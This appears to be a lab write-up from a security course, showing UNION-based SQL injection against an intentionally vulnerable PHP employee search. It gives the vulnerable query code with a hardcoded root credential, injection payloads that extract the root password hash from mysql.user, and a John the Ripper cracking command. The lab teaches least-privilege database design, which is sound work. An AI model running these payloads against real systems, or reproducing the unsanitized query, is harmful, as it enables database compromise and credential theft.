# Lab 5 — Cracking the MySQL/MariaDB Root Password via UNION-Based SQLi

## Vulnerable code (`lab5.php`)

The employee search form puts the `search` POST parameter directly into a `LIKE` clause with no sanitization, and the query connects as the **root** MySQL account (not a low-privilege app user like in the other labs):

```php
$query = "SELECT * FROM employee WHERE lname LIKE '%" . $_POST['search'] . "%';";
$conn = new mysqli("localhost", "root", "mysql337570", "ddii");
```

The results are rendered directly into an HTML table (3 visible columns: first name, last name, email), which makes this a classic **UNION-based injection**.

## Step 1 — Find the number of columns

Closing the `LIKE` clause and using `UNION SELECT` with 6 placeholder values confirms the query returns 6 columns, 3 of which land in the visible table:

```sql
' union select 1,2,3,4,5,6 #
```

![UNION payload with 6 columns, showing existing employees plus the injected row "1,2,3"](image1.png)

## Step 2 — Confirm the injected DB user

Replacing the first placeholder with `user()` confirms the query is running as **`root@localhost`** — a privileged account, which is what makes password extraction possible here:

```sql
' union select user(),2,3,4,5,6 #
```

![UNION payload revealing user() as root@localhost](image2.png)

## Step 3 — Pull the root account's password hash

Since the connection is root, `mysql.user` can be queried directly for the stored password hash:

```sql
' union select (select password from mysql.user where user='root' and host='localhost'),2,3,4,5,6 #
```

![UNION payload extracting the root password hash from mysql.user](image3.png)

This returns the hash: `*64C0DEF592CD71E0F55A123EC10C31DDC10B60B5`

## Step 4 — Crack the hash with John the Ripper

The hash format (`mysql-sha1` / MySQL 4.1+) is cracked offline against the rockyou.txt wordlist:

```
john -w=/usr/share/wordlists/rockyou.txt mysql.hash
```

![John the Ripper cracking the hash, recovering mysql337570](image4.png)

## Result

**Cracked root password: `mysql337570`**

## Takeaway

Running application queries as `root` (or any privileged account) turns an ordinary UNION-based injection into full credential theft — once arbitrary `SELECT`s are possible, `mysql.user` itself is fair game. Applications should connect to the database with a dedicated, least-privilege account that has no access to system tables like `mysql.user`, so that even a successful SQL injection can't reach the server's own credentials.
